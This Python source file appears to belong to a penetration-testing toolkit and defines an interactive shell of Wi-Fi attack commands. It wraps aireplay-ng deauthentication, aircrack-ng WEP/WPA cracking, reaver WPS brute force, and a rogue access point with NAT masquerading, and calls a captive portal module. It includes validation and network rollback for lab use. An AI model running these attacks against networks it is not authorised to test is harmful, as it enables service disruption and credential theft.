# SPDX-License-Identifier: AGPL-3.0-only
# Copyright (C) 2024-2026 Mateo Galagorri. Additional terms: NOTICE.md
import cmd2, platform, re, time
from pathlib import Path
import utils.run_task as rt
from cmd2 import with_default_category
import utils.string_format as sf
from utils.check_var import check_vars
from utils.base_shell import BaseShell
from utils.validation import safe_filename, valid_interface
from utils.storage import atomic_write
from utils.network_session import NetworkSession

PLATFORM_SYSTEM = platform.system()


@with_default_category("Main commands")
class WifiShell(BaseShell):
    def __init__(self):
        super().__init__("Wifi", "Wi-Fi hacking tools")
        self.adapter = self.masq_interface = self.wpa_type = self.wordfile = ""
        self.wifi_bssid = self.channel = self.device_bssid = self.capfile = ""
        self.ap_adapter = self.ssid = self.ap_channel = ""
        self._network_session = None
        self.add_settable(cmd2.Settable("adapter", str, "Wifi adapter name", self))
        self.add_settable(cmd2.Settable("masq_interface", str, "Interface name to masquerade traffic", self))
        self.add_settable(cmd2.Settable("wpa_type", str, "Wifi Password Type: 1 (WEP) / 2 (WPA-PSK)", self))
        self.add_settable(cmd2.Settable("capfile", str, ".cap file path", self, completer=cmd2.Cmd.path_complete))
        self.add_settable(cmd2.Settable("wordfile", str, "Wordfile file path", self, completer=cmd2.Cmd.path_complete))
        self.add_settable(cmd2.Settable("wifi_bssid", str, "Target Wifi BSSID", self))
        self.add_settable(cmd2.Settable("channel", str, "Target Wifi Channel", self))
        self.add_settable(cmd2.Settable("device_bssid", str, "Target Device BSSID", self))
        self.add_settable(cmd2.Settable("ap_adapter", str, "Adapter name for AP", self))
        self.add_settable(cmd2.Settable("ssid", str, "Wifi SSID for AP", self))
        self.add_settable(cmd2.Settable("ap_channel", str, "Channel number for AP", self))
        self.do_help("-v")

    def makeDNSMasqConf(self):
        atomic_write(self.results_dir / "dnsmasq.conf", f"""interface={self.ap_adapter}
bind-interfaces
dhcp-range=192.168.2.2,192.168.2.230,255.255.255.0,12h
dhcp-option=3,192.168.2.1
dhcp-option=6,192.168.2.1
no-hosts
host-record=captive.gateway.lan,192.168.2.1
no-resolv
server=8.8.8.8
listen-address=192.168.2.1""")

    def makeHostapdConf(self):
        atomic_write(self.results_dir / "hostapd.conf", f"""interface={self.ap_adapter}
driver=nl80211
ssid={self.ssid}
hw_mode=g
channel={self.ap_channel}
macaddr_acl=0
ignore_broadcast_ssid=0""")

    def validateAPConfig(self):
        if not valid_interface(self.ap_adapter) or not valid_interface(self.masq_interface):
            print(sf.fail("Invalid network interface name."))
            return False
        if self.ap_adapter == self.masq_interface:
            print(sf.fail("AP and uplink must be different interfaces."))
            return False
        try:
            channel = int(self.ap_channel)
        except ValueError:
            print(sf.fail("AP channel must be numeric."))
            return False
        if channel < 1 or channel > 196:
            print(sf.fail("AP channel is outside the supported range."))
            return False
        if not self.ssid or len(self.ssid.encode("utf-8")) > 32 or any(ord(value) < 32 or ord(value) == 127 for value in self.ssid):
            print(sf.fail("SSID must be a single line of at most 32 bytes."))
            return False
        return True

    def setFirewallRules(self):
        """Legacy API: apply one validated, recoverable network transaction."""
        if not self.validateAPConfig():
            return False
        session = NetworkSession(self.results_dir, self.ap_adapter, self.masq_interface)
        self._network_session = session
        try:
            session.apply()
            return True
        except (OSError, ValueError, RuntimeError) as exc:
            self.perror(f"AP setup failed: {exc}. Use restore_network to retry incomplete cleanup.")
            return False

    def reloadConf(self):
        with open(self.resultsPath + "saved.conf", "r") as f:
            data = {}
            for line in f.read().splitlines():
                if "=" in line:
                    key, _, val = line.partition("=")
                    data[key.strip()] = val.strip()
        self.adapter = data.get("adapter", "")
        self.wifi_bssid = data.get("wifi_bssid", "")
        self.channel = data.get("channel", "")
        self.device_bssid = data.get("device_bssid", "")
        self.capfile = data.get("capfile", "")
        self.ap_adapter = data.get("ap_adapter", "")
        self.ssid = data.get("ssid", "")
        self.ap_channel = data.get("ap_channel", "")

    def do_deAuthAttack(self, arg):
        "Start de-authentication attack"
        if check_vars([{"name": "wifi_bssid", "value": self.wifi_bssid}, {"name": "adapter", "value": self.adapter}]):
            if not self._validate_radio(bssid=True):
                return
            if self.device_bssid and not re.fullmatch(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", self.device_bssid):
                self.perror("device_bssid must be a MAC address (AA:BB:CC:DD:EE:FF).")
                return
            cmd = ["aireplay-ng", "-0", "0", "-a", self.wifi_bssid]
            if self.device_bssid:
                cmd.extend(["-c", self.device_bssid])
            cmd.append(self.adapter)
            self.run(cmd)

    def do_rogueAPAttack(self, arg):
        "Start a lab AP with journaled firewall changes; stop_rogue_ap restores them"
        if check_vars([{"name": "ssid", "value": self.ssid}, {"name": "ap_channel", "value": self.ap_channel}, {"name": "ap_adapter", "value": self.ap_adapter}]):
            if not self.masq_interface:
                self.masq_interface = input("Output interface to masquerade traffic: ").strip()
            if not self.validateAPConfig():
                return
            if input(f"Start lab AP {self.ssid!r} on {self.ap_adapter}, uplink {self.masq_interface}? [y/N]: ").strip().lower() != "y":
                return
            self.makeDNSMasqConf()
            self.makeHostapdConf()
            if not self.setFirewallRules():
                return
            session = self._network_session
            try:
                for command in (["hostapd", str(self.results_dir / "hostapd.conf")], ["dnsmasq", "-C", str(self.results_dir / "dnsmasq.conf"), "-d"]):
                    if session.data["status"] != "active":
                        raise RuntimeError("AP session stopped during startup")
                    record = self.run(command)
                    session.add_task(record)
                    rt.register_cleanup(record.task_id, session.rollback)
                # Catch immediate tool/config errors before declaring readiness.
                time.sleep(0.2)
                states = {record.task_id: record.status for record in rt.list_processes()}
                if any(states.get(task_id) != "running" for task_id in session.data["task_ids"]):
                    raise RuntimeError("An AP service exited during startup; inspect process_errors")
                self.poutput(f"Lab AP session {session.session_id} started; stop_rogue_ap restores the network.")
            except BaseException as exc:
                errors = session.rollback()
                self.perror("AP services failed to start. " + ("Cleanup needs restore_network: " + ", ".join(errors) if errors else "Network restored."))
                if not isinstance(exc, Exception):
                    raise

    def do_stop_rogue_ap(self, arg):
        "Stop only this AP's tasks and restore its network changes"
        if self._network_session is None:
            self.poutput("No AP session in this shell. Use restore_network for persisted sessions.")
            return
        errors = self._network_session.rollback()
        self.poutput("AP network restored." if not errors else "Incomplete cleanup; use restore_network: " + ", ".join(errors))

    def do_restore_network(self, arg):
        "Retry journaled cleanup after failure/restart: restore_network [SESSION_ID]"
        identifier = str(arg).strip()
        if identifier and (len(identifier) != 32 or any(value not in "0123456789abcdef" for value in identifier)):
            self.perror("Use the 32-character session ID shown in network-session-<ID>.json.")
            return
        paths = [self.results_dir / f"network-session-{identifier}.json"] if identifier else sorted(self.results_dir.glob("network-session-*.json"))
        for path in paths:
            try:
                session = NetworkSession.load(path, self.results_dir)
                if session.data["status"] == "restored":
                    continue
                errors = session.rollback()
                self.poutput(f"{session.session_id}: " + (", ".join(errors) if errors else "restored"))
            except (OSError, ValueError, RuntimeError) as exc:
                self.perror(f"Cannot restore {path.name}: {exc}")

    def postloop(self):
        if self._network_session is not None:
            errors = self._network_session.rollback()
            if errors:
                self.perror("Network cleanup incomplete; reopen wifi_hacking and run restore_network.")
        return super().postloop()

    def do_cpAttack(self, arg):
        "Start the selected lab captive portal with supervised task ownership"
        from Wifi.portal import start_portal
        return start_portal(self)

    def do_cleanup_portals(self, arg):
        "Remove interrupted candidate temporaries only from stopped portal sessions"
        from Wifi.portal import recover_portals
        try:
            recover_portals(self)
        except (OSError, ValueError) as exc:
            self.perror(f"Portal cleanup failed: {type(exc).__name__}")

    def do_monitor_mode(self, arg):
        "Enable monitor mode; set adapter to the returned monitor name, use managed_mode to undo"
        if check_vars([{"name": "adapter", "value": self.adapter}]):
            if self._validate_radio():
                self.run(["airmon-ng", "start", self.adapter])

    def do_managed_mode(self, arg):
        "Stop monitor mode for the configured monitor adapter (airmon-ng stop)"
        if self._validate_radio():
            self.run(["airmon-ng", "stop", self.adapter])

    def _validate_radio(self, *, bssid=False, channel=False):
        if not valid_interface(self.adapter):
            self.perror("Set adapter to a valid network interface name.")
            return False
        if bssid and not re.fullmatch(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", self.wifi_bssid):
            self.perror("wifi_bssid must be a MAC address (AA:BB:CC:DD:EE:FF).")
            return False
        if channel:
            try:
                if not 1 <= int(self.channel) <= 196:
                    raise ValueError
            except ValueError:
                self.perror("channel must be an integer between 1 and 196.")
                return False
        return True

    def do_show_wifis(self, arg):
        "Show available wifis"
        if check_vars([{"name": "adapter", "value": self.adapter}]):
            if self._validate_radio():
                self.run(["airodump-ng", "--band", "abg", self.adapter, "-w", str(self.results_dir / "availableWifis")])

    def do_wifi_monitor(self, arg):
        "Monitor selected Wifi"
        if check_vars([{"name": "channel", "value": self.channel}, {"name": "wifi_bssid", "value": self.wifi_bssid}]):
            if not self._validate_radio(bssid=True, channel=True):
                return
            output_file = str(self.results_dir / f"{safe_filename(self.wifi_bssid)}_{time.time_ns()}")
            self.run(["airodump-ng", "--band", "abg", "-c", self.channel, "--bssid", self.wifi_bssid, "-w", output_file, self.adapter])
            self.capfile = output_file + "-01.cap"

    def do_wifi_passw_crack(self, arg):
        "Wifi password crack"
        if check_vars([{"name": "wpa_type", "value": self.wpa_type}, {"name": "wordfile", "value": self.wordfile}, {"name": "capfile", "value": self.capfile}]):
            if not re.fullmatch(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", self.wifi_bssid):
                self.perror("Set wifi_bssid to a MAC address.")
                return
            if not Path(self.wordfile).is_file() or not Path(self.capfile).is_file():
                self.perror("wordfile and capfile must be existing files.")
                return
            if self.wpa_type == "1":
                self.run(["aircrack-ng", "-a1", "-b", self.wifi_bssid, "-w", self.wordfile, self.capfile])
            elif self.wpa_type == "2":
                self.run(["aircrack-ng", "-a2", "-b", self.wifi_bssid, "-w", self.wordfile, self.capfile])
            else:
                print("Invalid password type. Use 1 (WEP) or 2 (WPA-PSK).")

    def do_wps_show(self, arg):
        "Show available WPS"
        if check_vars([{"name": "adapter", "value": self.adapter}]):
            if self._validate_radio():
                self.run(["wash", "-i", self.adapter, "-O", str(self.results_dir / "WPS_scan")])

    def do_wps_crack(self, arg):
        "WPS crack"
        if check_vars([{"name": "adapter", "value": self.adapter}, {"name": "wifi_bssid", "value": self.wifi_bssid}, {"name": "channel", "value": self.channel}]):
            if self._validate_radio(bssid=True, channel=True):
                self.run(["reaver", "-i", self.adapter, "-b", self.wifi_bssid, "-c", self.channel, "-O", str(self.results_dir / "WPSCrack")])


def main():
    WifiShell().cmdloop()
